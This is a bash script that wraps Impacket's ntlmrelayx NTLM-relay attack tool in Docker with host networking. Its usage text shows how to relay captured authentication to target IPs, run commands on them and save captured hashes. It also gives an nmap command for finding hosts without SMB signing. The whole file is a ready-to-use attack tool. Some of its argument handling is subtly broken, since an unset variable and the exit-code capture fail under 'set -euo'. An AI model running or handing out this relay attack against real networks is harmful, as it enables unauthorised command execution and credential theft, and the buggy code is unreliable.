#!/usr/bin/env bash
#
# relay.sh — NTLM relay in one file (Impacket 0.9.19, Docker, host networking)
#
#   ./relay.sh <ip> [flags...]         relay to a host
#   ./relay.sh -tf /path/targets.txt   relay to a list (absolute or relative)
#   ./relay.sh build | help
#
set -euo pipefail

IMAGE="impacket-relay:0.9.19"
VER="0.9.19"

usage() {
  cat <<EOF
relay.sh — NTLM relay, one file (Impacket $VER in Docker)

USAGE
  ./relay.sh <target-ip> [flags...]     relay to a single host
  ./relay.sh -tf /path/to/targets.txt   relay to a list of hosts
  ./relay.sh build                      (re)build the image, then exit
  ./relay.sh help                       this

EXAMPLES
  ./relay.sh 10.10.10.134 -c whoami
  ./relay.sh -tf ~/workspace/targets.txt -ef hashes.txt
  ./relay.sh --no-http --no-smb -t 10.10.10.134

NOTES
  * Bare IPs become -t <ip> automatically; everything else passes through.
  * Input files resolve from \$PWD or as absolute paths, are copied into a throwaway
    temp dir (deleted on exit), and output files (-ef/-of/...) are copied back to
    the path you gave. Nothing else is left behind.
  * "Signing required" on a target means it will not relay. Check first:
      nmap --script=smb2-security-mode.nse -p445 <net>/24 --open
EOF
}

build_image() {
  docker image inspect "$IMAGE" >/dev/null 2>&1 && return 0
  echo "[*] building $IMAGE (impacket $VER), one time only..." >&2
  local ctx; ctx="$(mktemp -d)"
  cat >"$ctx/Dockerfile" <<EOF
FROM python:2.7-slim
RUN pip install --no-cache-dir impacket==$VER
WORKDIR /workdir
ENTRYPOINT ["ntlmrelayx.py"]
CMD ["--help"]
EOF
  docker build -q -t "$IMAGE" "$ctx" >/dev/null
  rm -rf "$ctx"
}

[ $# -eq 0 ] && { usage; exit 1; }

WORK="$(mktemp -d)"
cleanup() { rm -rf "$WORK"; }
trap cleanup EXIT INT TERM

IN_FILES=()    # host paths staged in
OUT_SPECS=()   # "containerName|hostPath" to copy back on exit

stage_in() {                 # $1 = path as typed -> prints basename
  local p="$1" src
  if [ -f "$p" ]; then src="$p"; elif [ -f "$PWD/$p" ]; then src="$PWD/$p"; else return 1; fi
  cp "$(realpath "$src")" "$WORK/$(basename "$src")"
  basename "$src"
}

copy_out() {                 # $1 = container name, $2 = host path as typed
  local n="$1" p="$2" dest
  [ -f "$WORK/$n" ] || return 0
  case "$p" in /*) dest="$p" ;; *) dest="$PWD/$p" ;; esac
  mkdir -p "$(dirname "$dest")"
  cp "$WORK/$n" "$dest"
  echo "[*] wrote $dest" >&2
}

# --------------------------------------------------------------- parse arguments
FINAL=()
i=0
while [ $i -lt $# ]; do
  i=$((i+1))
  a="${!i}"
  case "$a" in
    help|--help|-h) usage; exit 0 ;;
    build)          build_image; echo "[*] $IMAGE ready"; exit 0 ;;

    -tf|-targets)
      i=$((i+1)); v="${!i}"
      b="$(stage_in "$v")" || { echo "[-] no such file: $v" >&2; exit 1; }
      IN_FILES+=("$v"); FINAL+=(-tf "$b") ;;

    -t|-target)
      i=$((i+1)); FINAL+=(-t "${!i}") ;;

    # output-style flags: stage the given path in, copy back on exit
    -ef|-of|-wh|-dcimport|-auth-hash|-hashes-file)
      i=$((i+1)); v="${!i}"
      if [ -f "$v" ] || [ -f "$PWD/$v" ]; then
        b="$(stage_in "$v")"; OUT_SPECS+=("$b|$v")
      else
        d="$WORK/out.txt"; OUT_SPECS+=("out.txt|${v%/}")
      fi
      FINAL+=("$a" "$(basename "$d")") ;;

    *)
      if [[ "$a" =~ ^[0-9]+(\.[0-9]+){3}(/[0-9-]+)?$ ]]; then
        FINAL+=(-t "$a")                 # bare IP -> -t automatically
      else
        FINAL+=("$a")
      fi ;;
  esac
done

[ ${#FINAL[@]} -eq 0 ] && { usage; exit 1; }
build_image

echo "[*] ntlmrelayx v$VER -> ${FINAL[*]}" >&2

docker run --rm -it \
  --net host \
  -v "$WORK:/workdir" \
  -w /workdir \
  "$IMAGE" \
  "${FINAL[@]}"
rc=$?

for s in ${OUT_SPECS[@]+"${OUT_SPECS[@]}"}; do
  copy_out "${s%%|*}" "${s#*|}"
done

exit $rc
